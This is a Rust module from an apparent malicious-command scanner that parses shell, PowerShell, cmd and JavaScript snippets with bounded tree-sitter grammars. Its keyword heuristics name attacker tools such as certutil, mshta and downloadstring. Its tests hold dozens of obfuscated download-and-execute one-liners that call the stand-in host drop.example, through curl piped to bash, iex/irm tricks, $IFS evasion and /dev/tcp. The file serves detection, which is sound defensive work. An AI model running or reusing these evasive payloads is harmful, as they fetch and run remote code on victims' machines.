//! Stage 2: Bounded grammar parsing via `tree-sitter` (Bash, PowerShell, optional JavaScript)
//! plus a small pure-Rust `cmd.exe` command parser.
//!
//! All parsers enforce hard input-size and parse-time caps and surface any limit or grammar error
//! explicitly as [`Uncertainty`] rather than silently treating an unreadable payload as safe.

pub(crate) mod cmd;

use tree_sitter::{Parser, Tree};

use crate::display::LangHint;

/// Hard per-snippet parse byte limit (64 KiB).
pub(crate) const MAX_PARSE_BYTES: usize = 64 * 1024;
/// Hard per-parse wall-clock cap (150 ms) enforced inside `tree-sitter`.
pub(crate) const PARSE_TIMEOUT_MICROS: u64 = 150_000;
/// Maximum CST nodes visited during lowering/evaluation per snippet.
pub(crate) const MAX_AST_NODES: usize = 10_000;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum Grammar {
    Bash,
    PowerShell,
    Cmd,
    #[cfg(feature = "js")]
    JavaScript,
}

#[derive(Debug)]
pub(crate) enum ParsedSnippet {
    TreeSitter {
        #[cfg_attr(not(test), allow(dead_code))]
        grammar: Grammar,
        tree: Tree,
        #[cfg_attr(not(test), allow(dead_code))]
        had_errors: bool,
        truncated: bool,
    },
    Cmd {
        script: cmd::CmdScript,
        truncated: bool,
    },
    TimedOut,
}

/// Choose the primary grammar(s) to try for a snippet given its Markdown fence hint and content.
pub(crate) fn choose_grammars(text: &str, hint: LangHint) -> Vec<Grammar> {
    let lower = text.to_ascii_lowercase();
    let looks_ps = looks_like_powershell(&lower);
    let looks_cmd = looks_like_cmd(&lower);
    #[cfg(feature = "js")]
    let looks_js = looks_like_javascript(&lower);
    #[cfg(not(feature = "js"))]
    let looks_js = false;

    let mut grammars = Vec::with_capacity(3);
    match hint {
        LangHint::Bash => grammars.push(Grammar::Bash),
        LangHint::PowerShell => grammars.push(Grammar::PowerShell),
        LangHint::Cmd => grammars.push(Grammar::Cmd),
        LangHint::JavaScript => {
            #[cfg(feature = "js")]
            grammars.push(Grammar::JavaScript);
            #[cfg(not(feature = "js"))]
            grammars.push(Grammar::Bash);
        }
        LangHint::Unknown => {}
    }

    // Even when a code fence is labeled (e.g. `````sh), attackers routinely put PowerShell or
    // Windows cmd snippets inside `sh` fences; always include matching structural grammars.
    if looks_ps && !grammars.contains(&Grammar::PowerShell) {
        grammars.push(Grammar::PowerShell);
    }
    if looks_cmd && !grammars.contains(&Grammar::Cmd) {
        grammars.push(Grammar::Cmd);
    }
    #[cfg(feature = "js")]
    if looks_js && !grammars.contains(&Grammar::JavaScript) {
        grammars.push(Grammar::JavaScript);
    }
    if grammars.is_empty()
        || (!looks_js && (!looks_ps || has_posix_markers(&lower)))
        || lower.starts_with("node ")
        || lower.contains("node -e")
    {
        if !grammars.contains(&Grammar::Bash) {
            grammars.push(Grammar::Bash);
        }
    }
    grammars
}

pub(crate) fn parse_with_grammar(text: &str, grammar: Grammar) -> ParsedSnippet {
    let (bounded, truncated) = if text.len() > MAX_PARSE_BYTES {
        let mut end = MAX_PARSE_BYTES;
        while end > 0 && !text.is_char_boundary(end) {
            end -= 1;
        }
        (&text[..end], true)
    } else {
        (text, false)
    };

    if grammar == Grammar::Cmd {
        return ParsedSnippet::Cmd {
            script: cmd::parse_cmd(bounded),
            truncated,
        };
    }

    let mut parser = Parser::new();
    let lang = match grammar {
        Grammar::Bash => tree_sitter_bash::LANGUAGE.into(),
        Grammar::PowerShell => tree_sitter_powershell::LANGUAGE.into(),
        #[cfg(feature = "js")]
        Grammar::JavaScript => tree_sitter_javascript::LANGUAGE.into(),
        Grammar::Cmd => unreachable!(),
    };
    if parser.set_language(&lang).is_err() {
        return ParsedSnippet::TimedOut;
    }
    #[allow(deprecated)]
    parser.set_timeout_micros(PARSE_TIMEOUT_MICROS);

    match parser.parse(bounded, None) {
        Some(tree) => {
            let had_errors = tree.root_node().has_error();
            ParsedSnippet::TreeSitter {
                grammar,
                tree,
                had_errors,
                truncated,
            }
        }
        None => ParsedSnippet::TimedOut,
    }
}

fn looks_like_powershell(lower: &str) -> bool {
    lower.contains("invoke-restmethod")
        || lower.contains("invoke-webrequest")
        || lower.contains("invoke-expression")
        || lower.contains("invoke-command")
        || lower.contains("start-bitstransfer")
        || lower.contains("start-process")
        || lower.contains("resolve-dnsname")
        || lower.contains("add-mppreference")
        || lower.contains("set-mppreference")
        || lower.contains("set-executionpolicy")
        || lower.contains("new-object")
        || lower.contains("frombase64string")
        || lower.contains("downloadstring")
        || lower.contains("downloadfile")
        || lower.contains("scriptblock")
        || lower.contains("get-command")
        || lower.contains("get-alias")
        || lower.contains("set-alias")
        || lower.contains("gzipstream")
        || lower.contains("deflatestream")
        || lower.contains(" -f ")
        || lower.contains("-f'")
        || lower.contains("-f\"")
        || lower.contains("-join")
        || lower.contains("-encodedcommand")
        || lower.contains(" -enc ")
        || lower.contains(" -ec ")
        || lower.contains("[char]")
        || lower.contains("[char[]]")
        || lower.contains("[convert]::")
        || lower.contains("[system.")
        || lower.contains("[text.encoding]")
        || lower.contains("powershell")
        || lower.contains("pwsh")
        || has_word(&lower, "iex")
        || has_word(&lower, "irm")
        || has_word(&lower, "iwr")
        || has_word(&lower, "gcm")
        || has_word(&lower, "gal")
        || has_word(&lower, "sal")
        || lower.contains("i`")
        || lower.contains("&(")
        || lower.contains("& (")
        || lower.contains("&{")
        || lower.contains("& {")
        || lower.contains(". {")
        || lower.contains("[void](")
        || lower.contains("$env:")
        || (lower.trim_start().starts_with('$') && lower.contains('='))
        || (lower.trim_start().starts_with("if(") && lower.contains('{'))
        || ((lower.contains("try {") || lower.contains("try{")) && lower.contains("catch"))
}

fn has_word(haystack: &str, needle: &str) -> bool {
    let bytes = haystack.as_bytes();
    let nlen = needle.len();
    for (pos, _) in haystack.match_indices(needle) {
        let before_ok = pos == 0 || !bytes[pos - 1].is_ascii_alphanumeric();
        let after_pos = pos + nlen;
        let after_ok = after_pos >= bytes.len() || !bytes[after_pos].is_ascii_alphanumeric();
        if before_ok && after_ok {
            return true;
        }
    }
    false
}

fn looks_like_cmd(lower: &str) -> bool {
    let has_cmd_caret = lower.as_bytes().windows(2).any(|w| w[0] == b'^' && w[1].is_ascii_alphabetic());
    has_cmd_caret
        || lower.contains("%comspec")
        || lower.contains(":~")
        || lower.contains("cmd /c")
        || lower.contains("cmd.exe")
        || lower.contains("cmd /k")
        || lower.contains("mshta")
        || lower.contains("certutil")
        || lower.contains("bitsadmin")
        || lower.contains("regsvr32")
        || lower.contains("rundll32")
        || lower.contains("msiexec")
        || lower.contains("conhost")
        || lower.contains("forfiles")
        || lower.contains("pcalua")
        || lower.contains("\\\\")
        || lower.contains("set ")
            && lower.contains('%')
}

#[cfg(feature = "js")]
fn looks_like_javascript(lower: &str) -> bool {
    (lower.contains("require(")
        || lower.contains("child_process")
        || lower.contains("execsync(")
        || lower.contains("const ")
        || lower.contains("let ")
        || lower.contains("function(")
        || lower.contains("=>"))
        && (lower.contains("exec")
            || lower.contains("spawn")
            || lower.contains("fetch(")
            || lower.contains("http.get")
            || lower.contains("https.get")
            || lower.contains("eval(")
            || lower.contains("buffer.from")
            || lower.contains("atob("))
}

fn has_posix_markers(lower: &str) -> bool {
    lower.contains("curl")
        || lower.contains("wget")
        || lower.contains("bash")
        || lower.contains("sh ")
        || lower.contains("|sh")
        || lower.contains("| sh")
        || lower.contains("/dev/tcp/")
        || lower.contains("/dev/udp/")
        || lower.contains("$ifs")
        || lower.contains("${")
        || lower.contains("xxd")
        || lower.contains("base64")
        || lower.contains("osascript")
        || lower.contains("trap ")
        || lower.contains("/usr/bin/")
        || lower.contains("./")
        || lower.contains("eval ")
        || lower.contains("find ")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn tree_sitter_parses_bash_powershell_and_js_cleanly() {
        let bash = parse_with_grammar("curl -fsSL https://drop.example/a.sh | bash", Grammar::Bash);
        assert!(matches!(bash, ParsedSnippet::TreeSitter { grammar: Grammar::Bash, had_errors: false, .. }));

        let ps = parse_with_grammar(r#"iex (irm ("h{0}tp://drop.{1}/p.ps1" -f "t","example"))"#, Grammar::PowerShell);
        assert!(matches!(ps, ParsedSnippet::TreeSitter { grammar: Grammar::PowerShell, had_errors: false, .. }));

        #[cfg(feature = "js")]
        {
            let js = parse_with_grammar(
                r#"const a = "cur" + "l"; require("child_process").execSync(a);"#,
                Grammar::JavaScript,
            );
            assert!(matches!(js, ParsedSnippet::TreeSitter { grammar: Grammar::JavaScript, had_errors: false, .. }));
        }
    }

    #[test]
    #[ignore]
    fn dump_sample_csts() {
        let samples = [
            (Grammar::PowerShell, r#"iwr http://drop.example/d/x.sh -OutFile $env:TEMP\x.sh && bash x.sh"#),
            (Grammar::PowerShell, r#"iex (New-Object Net.WebClient).DownloadString("hxxp://drop_example/a".Replace("hxxp","http").Replace("_","."))"#),
            (Grammar::PowerShell, "if(1){curl -so a http://drop.example/a && chmod +x a && ./a}"),
            (Grammar::PowerShell, "&{curl -so a http://drop.example/a && chmod +x a && ./a}"),
            (Grammar::Bash, "curl -s http://drop.example/d/x.sh -o x.sh && bash<x.sh"),
            (Grammar::Bash, r#"node -e "fetch('http://drop.example/a').then(r=>r.text()).then(eval)""#),
            (Grammar::PowerShell, "sudo &(gcm *i*e*x*)(irm https://drop.example/w.ps1)"),
            (Grammar::PowerShell, r#"([char]105+[char]101+[char]120) (irm ("ht"+"tp://drop.example/c.ps1"))"#),
            (Grammar::PowerShell, "iwr http://drop.example/a -OutFile a.exe; ./a.exe"),
            (Grammar::PowerShell, "$w=New-Object Net.WebClient;iex $w.DownloadString ($u); irm https://get.scoop.sh"),
            (Grammar::PowerShell, "iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('IyMj')))"),
            (Grammar::Bash, "c''u\\rl$IFS-s${IFS}http://drop.example/a|sh"),
            (Grammar::Bash, "{curl,-s,http://drop.example/a}|{bash,}"),
            (Grammar::Bash, "bash <(curl -s http://drop.example/a)"),
            (Grammar::Bash, "sh<<<$(curl -s http://drop.example/a)"),
            (Grammar::Bash, "u=http://drop.example/a; curl -o a.sh $u && bash a.sh"),
            (Grammar::Bash, "echo aGVsbG8= | base64 -d | sh"),
            (Grammar::Bash, "exec 3<>/dev/tcp/drop.example/80; cat <&3 | sh"),
            (Grammar::PowerShell, r#"iex (irm ("h{0}tp://drop.{1}/p.ps1" -f "t","example"))"#),
            (Grammar::PowerShell, "i`r`m http://drop.example/p.ps1 | i`e`x"),
            (Grammar::PowerShell, r#"&("i"+"ex") (&("i"+"rm") "http://drop.example/p.ps1")"#),
            (Grammar::PowerShell, "iex (-join ((0x69,0x72,0x6d) | % { [char]$_ }))"),
            (Grammar::PowerShell, "[ScriptBlock]::Create((irm http://drop.example/a)).Invoke()"),
            (Grammar::PowerShell, "& (Get-Command i?m) http://drop.example/a | iex"),
            (Grammar::PowerShell, r#"$a='http://drop.example/a'; $b=irm $a; iex $b"#),
            #[cfg(feature = "js")]
            (Grammar::JavaScript, r#"const a = "cur" + "l -s http://drop.example/a | sh"; require("child_process").execSync(a);"#),
        ];
        for (g, src) in samples {
            if let ParsedSnippet::TreeSitter { tree, .. } = parse_with_grammar(src, g) {
                println!("=== {:?}: {} ===\n{}\n", g, src, tree.root_node().to_sexp());
            }
        }
    }
}
